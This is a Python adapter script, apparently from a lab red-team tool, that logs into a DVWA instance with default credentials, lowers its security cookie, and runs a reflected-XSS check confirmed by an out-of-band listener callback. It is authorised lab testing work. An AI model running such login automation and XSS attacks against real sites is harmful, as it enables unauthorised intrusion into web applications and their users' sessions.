"""DVWA reflected-XSS adapter for xss_callback.run()'s `path`/`param` parameters
(2026-12-24, unseen-target follow-up to docs/evidence/red/2026-12-24_unseen-target-dvwa.md).

Not part of services/red/red/domains/web/, for the same reason the SQLi/session adapters
next to it are kept out of it. `xss_callback.py` itself only gained `path`/`param`
parameters for this follow-up (the body/attribute/js-string context builders, the browser
visit, and `OobCallbackOracle`'s own standard -- an actual listener hit -- are all untouched).

DVWA's reflected-XSS page (`vulnerabilities/xss_r/`, `?name=`) needs a logged-in session
(`dvwaPageStartup(['authenticated', ...])`), unlike Juice Shop's search page -- so
`xss_callback.run()` also gained a `cookies` parameter (Playwright's own `add_cookies()`
shape) to seed its browser's cookie jar before the visit. This script logs in once over
plain HTTP (same CSRF dance as the other DVWA adapters) and passes that exact PHPSESSID
through `cookies=`; `run()` itself is otherwise unmodified.

Since DVWA's `lab_targets` network already carries both DVWA and the OOB listener, this also
runs the browser and the oracle's own `/hits` check against the listener's LAB-INTERNAL
address (`OOB_LISTENER_INTERNAL`) for both -- unlike Juice Shop, where the browser runs on
the host and needs the host-published listener instead.
"""

import asyncio
import re
import sys
from pathlib import Path

if "/app" not in sys.path and Path("/app").is_dir():
    sys.path.insert(0, "/app")

from red.adapters.http import HttpTool  # noqa: E402
from red.domains.web import xss_callback  # noqa: E402
from red.lab import OOB_LISTENER_INTERNAL  # noqa: E402
from red.scope import ScopeGuard  # noqa: E402

TOKEN_RE = re.compile(r"name=['\"]user_token['\"] value=['\"]([0-9a-f]+)['\"]")
XSS_R_PATH = "/vulnerabilities/xss_r/"


def _token(text: str) -> str | None:
    match = TOKEN_RE.search(text)
    return match.group(1) if match else None


def _dvwa_login_cookie(base_url: str) -> str:
    """Plain-HTTP login (same CSRF dance as unseen_target_dvwa_login.py), returning the
    PHPSESSID the browser needs to seed, since this network's DVWA has no published port a
    browser running elsewhere could reach directly."""
    base = base_url.rstrip("/")
    with HttpTool("EXR-20261224-DVXSSLG1", guard=ScopeGuard()) as http:
        root = http.request("GET", base + "/")
        set_cookie = root.headers.get("set-cookie") or ""
        match = re.search(r"PHPSESSID=([^;]+)", set_cookie)
        phpsessid = match.group(1) if match else None
        login_get = http.request("GET", base + "/login.php")
        csrf = _token(login_get.text)
        login_result = http.request(
            "POST", base + "/login.php",
            data={"username": "admin", "password": "password", "user_token": csrf or "", "Login": "Login"},
        )
        if login_result.status != 302 or "index.php" not in (login_result.headers.get("location") or ""):
            raise RuntimeError("DVWA login failed -- cannot proceed to the XSS check")
        if phpsessid is None:
            raise RuntimeError("no PHPSESSID issued -- cannot seed the browser's cookie jar")
        return phpsessid


async def _main(dvwa: str) -> None:
    run_id = "EXR-20261224-DVXSS1"
    phpsessid = _dvwa_login_cookie(dvwa)
    host = dvwa.split("://", 1)[1].split(":", 1)[0].split("/", 1)[0]
    cookies = [
        {"name": "PHPSESSID", "value": phpsessid, "domain": host, "path": "/"},
        {"name": "security", "value": "low", "domain": host, "path": "/"},
    ]

    print("Reflected XSS check against DVWA's own vulnerabilities/xss_r/?name=, logged in,")
    print("same OOB-callback oracle xss_callback.py already uses (a callback must fire).")
    finding = await xss_callback.run(
        run_id, base_url=dvwa, listener=OOB_LISTENER_INTERNAL,
        path=XSS_R_PATH, param="name", guard=ScopeGuard(), cookies=cookies,
    )
    print("  xss_callback.run() ->", finding)
    if finding is not None:
        print("  verdict:", finding.verdict, "| observed:", finding.proof.observed)


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://172.30.0.60"
    asyncio.run(_main(target))
